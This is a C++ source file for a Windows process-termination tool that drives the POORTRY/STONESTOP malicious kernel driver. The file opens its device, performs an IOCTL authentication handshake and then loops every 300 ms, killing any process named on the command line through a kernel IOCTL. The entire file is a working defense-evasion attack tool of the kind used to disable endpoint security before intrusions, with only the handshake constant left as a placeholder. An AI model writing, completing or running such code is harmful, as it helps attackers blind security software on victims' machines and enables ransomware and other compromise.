#include <Windows.h>
#include <TlHelp32.h>
#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

namespace {
    constexpr DWORD IOCTL_AUTH = 0x222088;
    constexpr DWORD IOCTL_KILL_PROCESS = 0x222094;
    // POORTRY/STONESTOP family device (Mandiant / rootkits.dev):
    // \Device\KApcHelper1, symlink \\.\KApcHelper1.
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\KApcHelper1";
    // Auth: user sends a pre-determined DWORD (loader constant, per-build),
    // receives a token, sends it back, receives the PID-masking multiplier.
    constexpr DWORD AUTH_SENTINEL = 0x504F5254; // "PORT" — placeholder, see README

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    DWORD bytesReturned;
    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    // 4-way auth handshake (0x222088): sentinel -> token -> token -> multiplier.
    // The sentinel is a per-build loader constant; if the handshake fails on
    // your sample, extract it from the Stonestop loader (see SKIPPED.md).
    DWORD multiplier = 1;
    {
        DWORD sentinel = AUTH_SENTINEL, token = 0;
        if (DeviceIoControl(hDevice, IOCTL_AUTH, &sentinel, sizeof(sentinel),
                            &token, sizeof(token), &bytesReturned, nullptr)) {
            printf("[+] Handshake step 1 ok, token=0x%08X\n", token);
            if (DeviceIoControl(hDevice, IOCTL_AUTH, &token, sizeof(token),
                                &multiplier, sizeof(multiplier), &bytesReturned, nullptr)) {
                printf("[+] Handshake done, PID multiplier=0x%08X\n", multiplier);
            } else {
                printf("[-] Handshake step 2 failed. Error: %lu (killing with unmasked PID)\n", GetLastError());
            }
        } else {
            printf("[-] Handshake step 1 failed. Error: %lu (killing with unmasked PID)\n", GetLastError());
        }
    }

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x222094 to terminate PID %lu (masked 0x%08X)...\n",
                   pid, pid * multiplier);

            DWORD maskedPid = pid * multiplier;
            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &maskedPid, sizeof(maskedPid),
                                           nullptr, 0,
                                           &bytesReturned, nullptr);
            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    printf("[*] POORTRY/STONESTOP (4.sys). Device \\\\.\\KApcHelper1 per Mandiant.\n");
    printf("[*] Note: PID masking multiplier comes from the 0x222088 handshake;\n");
    printf("[*] the sentinel DWORD is a per-build loader constant (placeholder 0x504F5254).\n");

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
